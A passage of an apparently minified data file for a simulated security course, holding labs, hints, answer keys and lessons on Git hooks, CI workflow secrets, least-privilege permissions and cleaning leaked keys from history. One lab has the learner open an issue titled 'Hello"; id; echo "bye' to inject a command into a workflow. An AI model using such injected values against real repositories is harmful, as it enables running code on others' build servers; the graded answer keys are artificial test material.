has the key in it. Replace it, commit, push."},{k:"if",cond:"!secret(harbourline/berth-board, BOARD_KEY) && fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/announce.yml, /secrets\\.BOARD_KEY/)",html:"The file asks for a secret that does not exist yet. Add it on Boatyard: Settings, Secrets."}],hints:["First on Boatyard: Settings, Secrets. The name is <code>BOARD_KEY</code>, the value stands in <code>announce.yml</code>.","Then in the file: <code>BOARD_KEY: ${{ secrets.BOARD_KEY }}</code>. Commit and push to <code>ci</code>.","Open <code>boatyard.example/harbourline/berth-board/settings/secrets</code>. Type the name <code>BOARD_KEY</code> and a value, and click Add secret. In the terminal, run <code>sed -i &#39;s/&quot;tp_live.*&quot;/${{ secrets.BOARD_KEY }}/&#39; .boatyard/workflows/announce.yml</code>. Commit and push it."],learnHtml:"Everybody who can read the repository has this key, and the log prints it too. In the settings, only workflows can read it, and the log shows stars. In real life, the old key must also be replaced, because it stood here for a month.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/secrets</code>.","Type the name <code>BOARD_KEY</code> and a value, and click Add secret.","In the terminal, run <code>sed -i &#39;s/&quot;tp_live.*&quot;/${{ secrets.BOARD_KEY }}/&#39; .boatyard/workflows/announce.yml</code>.","Commit and push it."]},titleHtml:"<code>announce.yml</code> contains a real key, and its log prints it. Save the key on Boatyard as the secret <code>BOARD_KEY</code>, and use the secret in the file. Push to <code>ci</code>"},{id:"inj",title:"`greet.yml` puts the title of an issue directly into a command. Try what that means: open an issue whose title makes the server run `id`",detail:"This is your own repository, so you may. Look at the lesson for a harmless title.",type:"simulated_state",condition:"runlogLike(harbourline/berth-board, Greet, /uid=\\d+\\(runner\\)/)",see:{t:"Script injection",id:"s-script-injection"},near:[{k:"if",cond:"hub-issue && !runlogLike(harbourline/berth-board, Greet, /uid=/)",html:"The issue was created, but the command did not run. Look at the log of Greet: the quotes must fit. Use <code>Hello&quot;; id; echo &quot;bye</code>."}],hints:["On Boatyard: Issues, New issue. The title must close the quotes, run <code>id</code>, and open quotes again.","The title: <code>Hello&quot;; id; echo &quot;bye</code>. Then look at the run called Greet under Actions.","Open <code>boatyard.example/harbourline/berth-board/issues/new</code>. Type the title <code>Hello&quot;; id; echo &quot;bye</code>. Click Create issue. Open Actions and look into the newest run of Greet."],learnHtml:"You only write a title, and a server runs it. The site puts your text into the script before the shell reads it. The quote in your title ends the text, and what follows is a command. <code>id</code> is harmless: it only prints the name of the user.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/issues/new</code>.","Type the title <code>Hello&quot;; id; echo &quot;bye</code>.","Click Create issue.","Open Actions and look into the newest run of Greet."]},titleHtml:"<code>greet.yml</code> puts the title of an issue directly into a command. Try what that means: open an issue whose title makes the server run <code>id</code>",detailHtml:"This is your own repository, so you may. Look at the lesson for a harmless title."},{id:"safe",title:"Repair `greet.yml` on `ci`: hand the title over in an environment variable, and use it in quotes",type:"simulated_state",condition:`fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/greet.yml, /env:\\s*\\n\\s+(\\w+):\\s*["']?\\$\\{\\{\\s*boatyard\\.event\\.issue\\.title\\s*\\}\\}[\\s\\S]*\\"[^\\"\\n]*\\$\\{?\\1/) && !fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/greet.yml, /(echo|printf)[^\\n]*\\$\\{\\{/)`,see:{t:"Script injection",id:"s-script-injection"},near:[{k:"if",cond:"fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/greet.yml, /env:/) && fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/greet.yml, /echo[^\\n]*\\$\\{\\{/)",html:"The variable is there, but the command still uses the dangerous form. Write <code>$TITLE</code> in the <code>echo</code> line."},{k:"if",cond:"has(/home/learner/berth-board/.boatyard/workflows/greet.yml, /env:/) && changed(/home/learner/berth-board, .boatyard/workflows/greet.yml)",html:"Good. Now commit and push."}],hints:["Below <code>- name: Say hello</code>, add <code>env:</code> with a line <code>TITLE: ${{ boatyard.event.issue.title }}</code>.","In the <code>run</code> line, use <code>&quot;Thank you for the issue: $TITLE&quot;</code>.","Write the step new: <code>env:</code>, below it <code>TITLE: ${{ boatyard.event.issue.title }}</code>, then <code>run: echo &quot;Thank you for the issue: $TITLE&quot;</code>. Commit and push to <code>ci</code>."],learnHtml:"Do not try to filter bad characters, you will forget one. Keep commands and data apart: the site writes the title into a variable, and the shell reads the variable. Whatever is in it, it is only text.",answer:{cmds:[`printf 'name: Greet\\non:\\n  issues:\\npermissions:\\n  contents: read\\njobs:\\n  greet:\\n    runs-on: ubuntu-latest\\n    steps:\\n      - name: Say hello\\n        env:\\n          TITLE: \${{ boatyard.event.issue.title }}\\n        run: echo "Thank you for the issue: $TITLE"\\n' > .boatyard/workflows/greet.yml`,'git commit -am "Treat the title of an issue as data"',"git push"]},titleHtml:"Repair <code>greet.yml</code> on <code>ci</code>: hand the title over in an environment variable, and use it in quotes"},{id:"perm",title:"Give the test workflow only the right to read: `permissions` with `contents: read`",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/test.yml, /^\\s*permissions:\\s*(\\{\\s*contents:\\s*read\\s*\\}|\\n\\s+contents:\\s*read\\b)/m) && !fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/test.yml, /:\\s*write/)",see:{t:"Small rights",id:"s-small-rights"},near:[{k:"if",cond:"has(/home/learner/berth-board/.boatyard/workflows/test.yml, /permissions/) && changed(/home/learner/berth-board, .boatyard/workflows/test.yml)",html:"The file is changed. Commit and push it."},{k:"if",cond:"fileLike(hub:harbourline/berth-board, ci, .boatyard/workflows/test.yml, /permissions",html:"*(read-all|write-all)/): That is one setting for everything. Name only what is needed: <code>contents: read</code>."}],hints:["The word is <code>permissions</code>. It can stand at the top level, for example below <code>on</code>.","Below it, two spaces further in: <code>contents: read</code>.","<code>sed -i &#39;s/^jobs:/permissions:\\n  contents: read\\njobs:/&#39; .boatyard/workflows/test.yml</code>, then commit and push."],learnHtml:"If somebody tricks this workflow tomorrow, the damage depends on what it may do. A test only has to read. Two lines take away everything else.",answer:{cmds:["sed -i 's/^jobs:/permissions:\\n  contents: read\\njobs:/' .boatyard/workflows/test.yml",'git commit -am "Let the test only read"',"git push"]},titleHtml:"Give the test workflow only the right to read: <code>permissions</code> with <code>contents: read</code>"},{id:"main",title:"Bring everything into `main` with a pull request. Its check is green",type:"simulated_state",condition:"fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/test.yml, /test\\.sh/) && !fileLike(hub:harbourline/berth-board, main, .boatyard/workflows/announce.yml, /tp_live_/) && pull(harbourline/berth-board, ci, merged)",see:{t:"Workflows on the server",id:"s-workflows-on-the-server"},near:[{k:"if",cond:"pull(harbourline/berth-board, ci, open, red)",html:"The check is red. Open Details and read the log."},{k:"if",cond:"pull(harbourline/berth-board, ci, open)",html:"The pull request is open. Merge it when the check is green."}],hints:["On Boatyard, open a pull request from <code>ci</code> to <code>main</code>.","When the check is green, merge it.","Open <code>boatyard.example/harbourline/berth-board/pull/new/ci</code>. Click Create pull request. Wait for the green check. Click Merge pull request."],learnHtml:"The dangerous files are still on <code>main</code>. Only the merge makes the repairs real. Look at the pull request before you merge: this time you are the one who changes workflows, so read every line.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/pull/new/ci</code>.","Click Create pull request.","Wait for the green check.","Click Merge pull request."]},titleHtml:"Bring everything into <code>main</code> with a pull request. Its check is green"}],flags:[],quiz:[{id:"q1",prompt:"Why are hooks on your computer not a security control?",options:["They work only on Linux","Everybody can skip or delete them","They start after the push, when it is too late","They are too slow to check more than a few files"],correct:1,explanation:"They help honest people to avoid mistakes. What must be enforced belongs on the server: required checks and branch rules.",promptHtml:"Why are hooks on your computer not a security control?",optionsHtml:["They work only on Linux","Everybody can skip or delete them","They start after the push, when it is too late","They are too slow to check more than a few files"],explHtml:"They help honest people to avoid mistakes. What must be enforced belongs on the server: required checks and branch rules."},{id:"q2",prompt:"On GitHub, where do workflow files live?",options:["`.github/workflows`","`workflows.txt`","`.git/workflows`","`/etc/workflows`"],correct:0,explanation:"Here it is `.boatyard/workflows`. On GitLab, one file `.gitlab-ci.yml` in the main folder does the job.",promptHtml:"On GitHub, where do workflow files live?",optionsHtml:["<code>.github/workflows</code>","<code>workflows.txt</code>","<code>.git/workflows</code>","<code>/etc/workflows</code>"],explHtml:"Here it is <code>.boatyard/workflows</code>. On GitLab, one file <code>.gitlab-ci.yml</code> in the main folder does the job."},{id:"q3",prompt:'Why is `echo "${{ boatyard.event.issue.title }}"` dangerous?',options:["The title becomes part of the script, and can contain commands","The title can be so long that the computer runs out of memory","It is not dangerous","`echo` prints the title in the log, where everybody can read it"],correct:0,explanation:"Everybody can choose a title. In an environment variable, the same text is only data.",promptHtml:"Why is <code>echo &quot;${{ boatyard.event.issue.title }}&quot;</code> dangerous?",optionsHtml:["The title becomes part of the script, and can contain commands","The title can be so long that the computer runs out of memory","It is not dangerous","<code>echo</code> prints the title in the log, where everybody can read it"],explHtml:"Everybody can choose a title. In an environment variable, the same text is only data."},{id:"q4",prompt:"The log shows `***` where the secret was. Is it protected now?",options:["Only against accidents. A script can print it backwards","Yes, because the site removes it from the memory of the computer","Yes, for 30 days","No, because `***` can be decoded"],correct:0,explanation:"Masking replaces the exact text. Whoever can change a workflow can get every secret that it may read. So protect changes of workflows.",promptHtml:"The log shows <code>***</code> where the secret was. Is it protected now?",optionsHtml:["Only against accidents. A script can print it backwards","Yes, because the site removes it from the memory of the computer","Yes, for 30 days","No, because <code>***</code> can be decoded"],explHtml:"Masking replaces the exact text. Whoever can change a workflow can get every secret that it may read. So protect changes of workflows."},{id:"q5",prompt:"A stranger opens a pull request from a fork. The workflow of the pull request gets no secrets. Why?",options:["It saves time, because secrets are slow","The stranger's code could send the secrets away","Forks are always private","It is an error of the site, and you should report it"],correct:1,explanation:"The pull request can change the scripts that the workflow runs. That is also why the first run of a new contributor often needs an approval.",promptHtml:"A stranger opens a pull request from a fork. The workflow of the pull request gets no secrets. Why?",optionsHtml:["It saves time, because secrets are slow","The stranger&#39;s code could send the secrets away","Forks are always private","It is an error of the site, and you should report it"],explHtml:"The pull request can change the scripts that the workflow runs. That is also why the first run of a new contributor often needs an approval."}],groups:[{title:"On your computer",checks:["hook","stop","skip","share"]},{title:"On the server",checks:["flow","code","exec"]},{title:"When strangers write",checks:["sec","inj","safe","perm","main"]}],walk:`<ol>
<li>Write the hook.</li>
<li>Try to commit a mistake.</li>
<li>Find the option that skips it.</li>
<li>Move it to <code>.githooks</code>.</li>
<li>Write the workflow on the branch <code>ci</code>.</li>
<li>Read the exit code.</li>
<li>Set the executable bit.</li>
<li>Move the key into a secret.</li>
<li>Open an issue with a tricky title.</li>
<li>Repair the workflow.</li>
<li>Set <code>permissions</code>.</li>
<li>Open and merge the pull request.</li>
</ol>
`,lessonHtml:`<p>People forget things. Machines do not. Git can start your scripts at certain moments: that is a <strong>hook</strong>. Hosting sites can do the same on their servers: that is a <strong>workflow</strong>. Together they check every change. And because they run code by themselves, attackers like them too.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>Write a hook, and share it with your team</li>
<li>Write a workflow and understand its log</li>
<li>Keep keys out of files and logs</li>
<li>Script injection: how the title of an issue becomes a command</li>
<li>Give a workflow only the rights that it needs</li>
</ul>
<h2 id="s-hooks-on-your-computer">Hooks on your computer</h2>
<p>A hook is an executable file in <code>.git/hooks</code> with a fixed name. If it ends with an exit code other than 0, Git stops.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Hook</th>
<th>Runs</th>
<th>Good for</th>
</tr>
</thead>
<tbody><tr>
<td><code>pre-commit</code></td>
<td>before a commit</td>
<td>quick tests, search for secrets</td>
</tr>
<tr>
<td><code>commit-msg</code></td>
<td>after you wrote the message</td>
<td>rules for messages</td>
</tr>
<tr>
<td><code>pre-push</code></td>
<td>before a push</td>
<td>slower tests</td>
</tr>
<tr>
<td><code>post-merge</code></td>
<td>after a merge or pull</td>
<td>install new dependencies</td>
</tr>
</tbody></table></div>
<pre><code class="language-bash">#!/usr/bin/env bash
bash test.sh || { echo &quot;The test failed. Nothing was committed.&quot;; exit 1; }
</code></pre>
<pre><code class="language-bash">chmod +x .git/hooks/pre-commit
</code></pre>
<p>Two limits:</p>
<ol>
<li><strong>They can be skipped.</strong> <code>git commit --no-verify</code> does not run them. They protect against mistakes, not against people.</li>
<li><strong>They are not in the repository.</strong> <code>.git</code> is never committed, so nobody else gets your hook. That is on purpose: otherwise a <code>git clone</code> could run foreign code on your computer.</li>
</ol>
<p>To share them, put them into a normal folder and let each person switch it on once:</p>
<pre><code class="language-bash">git config core.hooksPath .githooks
</code></pre>
<p>Look into such a folder before you do that in a foreign repository.</p>
<h2 id="s-workflows-on-the-server">Workflows on the server</h2>
<p>A workflow is a file in <strong>YAML</strong>: names, colons, and indentation with spaces. Two spaces for each level, never tabs.</p>
<pre><code class="language-yaml">name: Test
on: [push, pull_request]
permissions:
  contents: read
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Check the berth list
        run: ./test.sh
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Word</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>on</code></td>
<td>what starts it: <code>push</code>, <code>pull_request</code>, <code>schedule</code>, <code>workflow_dispatch</code> (a button), <code>issues</code></td>
</tr>
<tr>
<td><code>jobs</code></td>
<td>each job gets a fresh computer, the <strong>runner</strong></td>
</tr>
<tr>
<td><code>steps</code></td>
<td>one after the other. The first error stops the job</td>
</tr>
<tr>
<td><code>uses</code></td>
<td>a ready-made <strong>action</strong> from another repository</td>
</tr>
<tr>
<td><code>run</code></td>
<td>shell commands. A <code>|</code> allows several lines</td>
</tr>
<tr>
<td><code>env</code></td>
<td>environment variables</td>
</tr>
</tbody></table></div>
<p>The runner is empty at the start. That is why nearly every job begins with <code>checkout</code>, which gets your files.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Site</th>
<th>Place of the files</th>
</tr>
</thead>
<tbody><tr>
<td>Boatyard</td>
<td><code>.boatyard/workflows/*.yml</code></td>
</tr>
<tr>
<td>GitHub</td>
<td><code>.github/workflows/*.yml</code>, with <code>github.</code> instead of <code>boatyard.</code> in the expressions</td>
</tr>
<tr>
<td>GitLab</td>
<td><code>.gitlab-ci.yml</code>, with other words, but the same ideas</td>
</tr>
</tbody></table></div>
<h2 id="s-when-it-fails">When it fails</h2>
<p>Open the run and the red step. The last line has the <strong>exit code</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Code</th>
<th>Usually</th>
</tr>
</thead>
<tbody><tr>
<td>1</td>
<td>the program itself says no, for example a test failed</td>
</tr>
<tr>
<td>126</td>
<td>found, but <strong>not executable</strong></td>
</tr>
<tr>
<td>127</td>
<td>command not found</td>
</tr>
</tbody></table></div>
<p>For 126: Git stores one permission of a file, the executable bit. On your computer you started the script with <code>bash test.sh</code>, so you did not notice. Repair it:</p>
<pre><code class="language-bash">chmod +x test.sh
git add test.sh
</code></pre>
<p>On Windows, or if the file system has no such bit: <code>git update-index --chmod=+x test.sh</code>.</p>
<h2 id="s-secrets">Secrets</h2>
<p>Keys never belong into a workflow file. The site has a safe place for them: Settings, <strong>Secrets</strong>. In the file, you write only the name:</p>
<pre><code class="language-yaml">env:
  BOARD_KEY: \${{ secrets.BOARD_KEY }}
</code></pre>
<p>In the log, the value is replaced by <code>***</code>. That helps against accidents. It does not stop somebody who is allowed to change the workflow: he can print the key in another form. So:</p>
<ul>
<li>give out keys that can do little, and change them from time to time,</li>
<li>let changes in the workflow folder be reviewed by the right people (lab 14),</li>
<li>a key that once stood in a file is <strong>burned</strong>. Moving it is not enough, it has to be replaced (lab 13).</li>
</ul>
<h2 id="s-script-injection">Script injection</h2>
<p>Look at this step:</p>
<pre><code class="language-yaml">run: echo &quot;Thank you for the issue: \${{ boatyard.event.issue.title }}&quot;
</code></pre>
<p>The part in <code>\${{ }}</code> is replaced <strong>before</strong> the shell sees the line. If somebody opens an issue with the title</p>
<pre><code>Hello&quot;; id; echo &quot;bye
</code></pre>
<p>then the shell gets three commands: <code>echo &quot;...&quot;</code>, <code>id</code>, and <code>echo &quot;bye&quot;</code>. A stranger has run a command on your runner, without any right in the repository. Real attacks steal the token of the workflow in this way.</p>
<p><strong>All text that others can write is dangerous here</strong>: titles, descriptions, names of branches, comments, commit messages.</p>
<p><strong>Notice it:</strong> search for <code>\${{</code> in lines with <code>run</code>. Checkers such as <code>actionlint</code> and <code>zizmor</code> do that.</p>
<p><strong>Prevent it:</strong> give the text to the shell as a <strong>variable</strong>. Then it is data, never code:</p>
<pre><code class="language-yaml">env:
  TITLE: \${{ boatyard.event.issue.title }}
run: echo &quot;Thank you for the issue: $TITLE&quot;
</code></pre>
<p>It is the same idea as with SQL: keep commands and data apart. Try such titles only in your own repositories.</p>
<h2 id="s-small-rights">Small rights</h2>
<p>Every run gets an automatic token for the repository. If you say nothing, it can often write. Say what the workflow needs:</p>
<pre><code class="language-yaml">permissions:
  contents: read
</code></pre>
<p>For runs that belong to pull requests from forks, the site gives no secrets and only reading rights, because the code comes from a stranger. Be very careful with settings that change this. On GitHub, the event <code>pull_request_target</code> is the famous one.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>The runner really executes your commands, in a small simulated Linux. A few things are missing: caches, artifacts, matrix builds with several dimensions, and most ready-made actions.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/docs/githooks" target="_blank" rel="noopener noreferrer">The manual of githooks</a></li>
<li><a href="https://docs.github.com/en/actions/reference/workflows-and-actions/workflow-syntax" target="_blank" rel="noopener noreferrer">Workflow syntax, GitHub Docs</a></li>
<li><a href="https://docs.github.com/en/actions/concepts/security/script-injections" target="_blank" rel="noopener noreferrer">Script injections, GitHub Docs</a></li>
<li><a href="https://owasp.org/www-project-top-10-ci-cd-security-risks/" target="_blank" rel="noopener noreferrer">OWASP Top 10 CI/CD Security Risks</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"13-secrets",title:"Secrets in the history",summary:"A cloud key and a private key were pushed, and somebody has already used one of them. Stop the damage first, then clean the history, then make sure that it cannot happen again.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["git","secrets","filter-repo","incident","push protection"],objectives:["React to a leaked secret in the right order","Find secrets in all commits","Remove them from the whole history","Explain the limits of cleaning","Stop the next leak before it leaves the computer"],standards:{cwe:["CWE-798","CWE-540","CWE-312"],owasp:["A07:2021","CICD-SEC-6"],mitre_attack:["T1552.001","T1552.004","T1078.004"],nist:["SP 800-61","SP 800-218"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","boatyard","gitgraph","editor","files","guide"],open:["terminal","boatyard"],banner:!1,notify:{title:"From: Boatyard",body:"Secret scanning found two secrets in harbourline/berth-board. The repository was public for two weeks. Please look at the alerts as soon as possible.",icon:"boatyard"},files:[{path:"/home/learner/canary.txt",age:1,content:`This key is a dummy for testing the push protection. It opens nothing.
GTKADUMMYDUMMY234567
`}],git:{ssh:!0,tab:"hist",gantry:{keys:[{id:"k1",name:"backup",value:"GTKAR7M2QX5TJ4WZ9KEE",days:200,log:[[3,"10.20.4.60","storage.put"],[2,"10.20.4.60","storage.put"],[1,"10.20.4.60","storage.put"]]},{id:"k2",name:"board-deploy",value:"GTKAH4V6PL2NC8XD3QSB",days:90,log:[[20,"10.20.4.31","storage.put"],[12,"10.20.4.31","storage.put"],[9.1,"198.51.100.77","account.whoami"],[9.09,"198.51.100.77","storage.list"],[9.08,"198.51.100.77","storage.get"],[8.4,"198.51.100.77","compute.start"]]}]},hub:{at:"/harbourline/berth-board/security/secret-scanning",repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",collab:{mary:"admin",paige:"write",martin:"write",learner:"admin"},settings:{scan:!0},steps:[{c:"Add the berth list",by:"mary",days:60,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`,".gitignore":`*.log
`}},{c:"Add a script that uploads the board",by:"martin",days:25,f:{"upload.sh":{mode:"100755",data:`#!/usr/bin/env bash
set -euo pipefail
. ./deploy.env
echo "uploading berths.csv with key \${GANTRY_KEY:0:8}..."
`},"deploy.env":`# settings for upload.sh
GANTRY_BUCKET=harbourline-board
GANTRY_KEY=GTKAH4V6PL2NC8XD3QSB
`}},{c:"Add berth 3",by:"paige",days:22,a:{"berths.csv":`3,Kestrel,2026-10-27
`}},{c:"Let the server fetch updates",by:"martin",days:20,f:{id_deploy:`-----BEGIN OPENSSH PRIVATE KEY-----
c2ltdWxhdGVkIGtleSwgdGhpcyBvcGVucyBub3RoaW5nIGF0IGFsbA==
-----END OPENSSH PRIVATE KEY-----
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.

The server fetches updates with the key \`id_deploy\`.
`}},{t:"v1.0",msg:"First version",by:"mary"},{c:"Remove the private key, sorry",by:"martin",days:19.9,f:{id_deploy:null}},{c:"Add berth 4",by:"mary",days:10,a:{"berths.csv":`4,Cormorant,2026-11-08
`}}],deployKeys:[{title:"board server",login:"board-server",write:!1,used:2}]}],audit:[{days:16,by:"martin",act:"repo.access",what:"harbourline/berth-board",more:"public"},{days:2,by:"mary",act:"repo.access",what:"harbourline/berth-board",more:"private"}]},repos:[{path:"/home/learner/berth-board",clone:"hub:harbourline/berth-board",url:"git@boatyard.example:harbourline/berth-board.git"}]}},checks:[{id:"alert",title:"Look at the alerts on Boatyard. In which file is the Gantry Cloud access key?",type:"answer_submitted",prompt:"File name",accept:["deploy.env"],see:{t:"The order",id:"s-the-order"},near:[{k:"ans",v:"id_deploy",html:"That is the other alert, the private key. Where is the Gantry Cloud key?"},{k:"ans",v:"upload.sh",html:"This script reads the key, but the value stands in another file."}],hints:["The page with the alerts is open already. Click the one about Gantry Cloud.","Look at the list Found in.","The file is <strong>deploy.env</strong>."],learnHtml:"The scanner reads every commit, also the old ones. An alert shows the kind of secret, the file, the line and the commit. Two alerts are open here.",answer:{v:"deploy.env"},titleHtml:"Look at the alerts on Boatyard. In which file is the Gantry Cloud access key?"},{id:"used",title:"Has somebody used this key? Ask the service: `gantryctl keys list`, then the log of the key. Which foreign address do you see?",type:"answer_submitted",prompt:"IP address",accept:["198.51.100.77"],see:{t:"The order",id:"s-the-order"},near:[{k:"ans",v:"10.20.4.31",html:"That is this computer, dev01. Look for an address from outside."},{k:"ans",v:"10.20.4.60",html:"That is our backup server. Look at the other key."}],hints:["<code>gantryctl keys list</code> shows the keys of the company. Compare the first eight characters.","The key is k2: <code>gantryctl keys log k2</code>.","The address that is not yours is <strong>198.51.100.77</strong>. It asked who am I, listed the storage, fetched something and started a computer."],learnHtml:"Now you find out whether this is a mistake or an attack. The repository was public for two weeks. The log of the service shows who has used the key. Your own computers have addresses that begin with 10.20.4.",answer:{v:"198.51.100.77"},titleHtml:"Has somebody used this key? Ask the service: <code>gantryctl keys list</code>, then the log of the key. Which foreign address do you see?"},{id:"revoke",title:"First things first: revoke this key at the service. Not the other one, the backup needs it",type:"simulated_state",condition:"revoked(k2) && !revoked(k1)",see:{t:"The order",id:"s-the-order"},near:[{k:"if",cond:"revoked(k1)",html:"You have switched off the key of the backup. In real life, the phone would ring now. Use Reset to repair the lab, and look at the list before you type."}],hints:["The tool has a command for it. Take care with the ID.","<code>gantryctl keys revoke k2</code>"],learnHtml:"A stranger is using the key. Every minute counts, so you do not wait until the history is clean. After this command, all copies of the key in the world are worthless.",answer:{cmds:["gantryctl keys revoke k2"]},titleHtml:"First things first: revoke this key at the service. Not the other one, the backup needs it"},{id:"dkey",title:"The private key `id_deploy` belongs to the deploy key of the server. Delete that deploy key on Boatyard",detail:"Settings of the repository, Deploy keys.",type:"simulated_state",condition:"hub-deploykey-deleted",see:{t:"The order",id:"s-the-order"},near:[{k:"if",cond:"hub-key-deleted",html:"That was a key of your own account. The deploy key is in the settings of the repository."}],hints:["On Boatyard: the repository, Settings, Deploy keys.","Click Delete next to board server.","Open <code>boatyard.example/harbourline/berth-board/settings/keys</code>. Click Delete."],learnHtml:"The second secret is the private half of an SSH key. The matching public half is a deploy key on Boatyard: whoever has the private one can read the repository. It is dead as soon as the public half is deleted. The server gets a new pair later.",answer:{steps:["Open <code>boatyard.example/harbourline/berth-board/settings/keys</code>.","Click Delete."]},titleHtml:"The private key <code>id_deploy</code> belongs to the deploy key of the server. Delete that deploy key on Boatyard",detailHtml:"Settings of the repository, Deploy keys."},{id:"untrack",title:"`deploy.env` should stay on your disk, but Git must forget it, now and in future. Commit that",type:"simulated_state",condition:"exists(/home/learner/berth-board/deploy.env) && nointree(/home/learner/berth-board, HEAD, deploy.env) && ignored(/home/learner/berth-board, deploy.env) && intree(/home/learner/berth-board, HEAD, .gitignore) && cleantree(/home/learner/berth-board)",see:{t:"Deleting does not help",id:"s-deleting-does-not-help"},near:[{k:"if",cond:"gone(/home/learner/berth-board/deploy.env)",html:"The file is gone from the disk. Bring it back: <code>git show HEAD~1:deploy.env &gt; deploy.env</code> (or <code>HEAD:</code> if you have not committed yet). <code>--cached</code> avoids that."},{k:"if",cond:"tracked(/home/learner/berth-board, deploy.env) && ignored(/home/learner/berth-board, deploy.env)",html:"<code>.gitignore</code> does not work for files that Git already tracks. <code>git rm --cached deploy.env</code>."},{k:"if",cond:"untracked(/home/learner/berth-board, deploy.env) && !ignored(/home/learner/berth-board, deploy.env)",html:"Git forgets it now, but nothing prevents the next accident. Add <code>deploy.env</code> to <code>.gitignore</code>."}],hints:["<code>git rm --cached deploy.env</code>, then add the name to <code>.gitignore</code>.","<code>echo deploy.env &gt;&gt; .gitignore</code>, then add and commit.","<code>git rm --cached deploy.env</code>, <code>echo deploy.env &gt;&gt; .gitignore</code>, <code>git add .gitignore</code>, <code>git commit -m &quot;Stop tracking deploy.env&quot;</code>."],learnHtml:"<code>git rm</code> would also delete the file from your disk, and the script needs it. With <code>--cached</code>, only Git forgets it. The line in <code>.gitignore</code> prevents that the next <code>git add .</code> brings it back.",answer:{cmds:["git rm --cached deploy.env","echo deploy.env >> .gitignore","git add .gitignore",'git commit -m "Stop tracking deploy.env"']},titleHtml:"<code>deploy.env</code> should stay on your disk, but Git must forget it, now and in future. Commit that"},{id:"still",title:"Push that. Then prove that the key is still in the history",type:"simulated_state",condition:"nointree(hub:harbourline/berth-board, main, deploy.env) && said(/^git (log|show|grep)/, /GTKAH4V6PL2NC8XD3QSB/)",see:{t:"Deleting does not help",id:"s-deleting-does-not-help"},near:[{k:"if",cond:"nointree(/home/learner/berth-board, HEAD, deploy.env) && intree(hub:harbourline/berth-board, main, deploy.env)",html:"Not pushed yet: <code>git push</code>."},{k:"cmd",re:"^git log -S",fl:"",html:"That lists the commits. Add <code>-p</code>, so that the lines appear too."}],hints:["<code>git push</code>, then search all commits for the key.","<code>git log -p --all -S GTKAH4V6</code>"],learnHtml:"Many people stop here and feel safe. The file list on the website looks clean. But one command shows everything, and an attacker knows this command.",answer:{cmds:["git push","git log -p --all -S GTKAH4V6"]},titleHtml:"Push that. Then prove that the key is still in the history"},{id:"fresh",title:"Make a fresh clone in `~/clean` for the big cleaning",type:"simulated_state",condition:"repo(/home/learner/clean) && histLike(/home/learner/clean, /GTKAH4V6/) || repo(/home/learner/clean) && git-filter-repo",see:{t:"Rewrite the whole history",id:"s-rewrite-the-whole-history"},near:[{k:"cmd",re:"^cp -",fl:"",html:"A copy of the folder is not a fresh clone, and the tool will refuse. Use <code>git clone</code>."}],hints:["<code>git clone</code> with a second word: the name of the new folder.","<code>git clone git@boatyard.example:harbourline/berth-board.git ~/clean</code>"],learnHtml:"The next tool rewrites everything and throws away the old commits at once, also the reflog. In a fresh copy, a mistake costs nothing.",answer:{cmds:["git clone git@boatyard.example:harbourline/berth-board.git ~/clean"]},titleHtml:"Make a fresh clone in <code>~/clean</code> for the big cleaning"},{id:"files",title:"In `~/clean`, remove the files `deploy.env` and `id_deploy` from every commit, with `git filter-repo`",type:"simulated_state",condition:"git-filter-repo && cleanhistLike(/home/learner/clean, /GTKAH4V6|PRIVATE KEY/) && histLike(/home/learner/clean, /Cormorant/) && intree(/home/learner/clean, HEAD, upload.sh)",see:{t:"Rewrite the whole history",id:"s-rewrite-the-whole-history"},near:[{k:"if",cond:"git-filter-refused && !git-filter-repo",html:"The tool wants a fresh clone. Go to <code>~/clean</code>. Do not use <code>--force</code> in your working copy."},{k:"if",cond:"git-filter-repo && histLike(/home/learner/clean, /PRIVATE KEY/)",html:"One of the two is still there. Run it again with both files, or only with the missing one."},{k:"if",cond:"git-filter-repo && !histLike(/home/learner/clean, /Cormorant/)",html:"Without <code>--invert-paths</code>, the tool keeps only these files and deletes the rest. Remove the folder and start again with a fresh clone."}],hints:["<code>cd ~/clean</code>. The options are <code>--invert-paths</code> and two times <code>--path</code>.","<code>git filter-repo --invert-paths --path deploy.env --path id_deploy</code>","Then check with <code>git log -p --all -S GTKA</code>. It must stay silent."],learnHtml:"Both files have no other purpose, so they can go completely. <code>--path</code> names them, <code>--invert-paths</code> says: everything except these. The tool walks through all commits and writes them again.",answer:{cmds:["cd ~/clean","git filter-repo --invert-paths --path deploy.env --path id_deploy","git log -p --all -S GTKA"]},titleHtml:"In <code>~/clean</code>, remove the files <code>deploy.env</code> and <code>id_deploy</code> from every commit, with <code>git filter-repo</code>"},{id:"force",title:"Push the clean history over the old one: all branches and all tags",detail:"The tool has removed the remote, so that you think first. Its address was in the 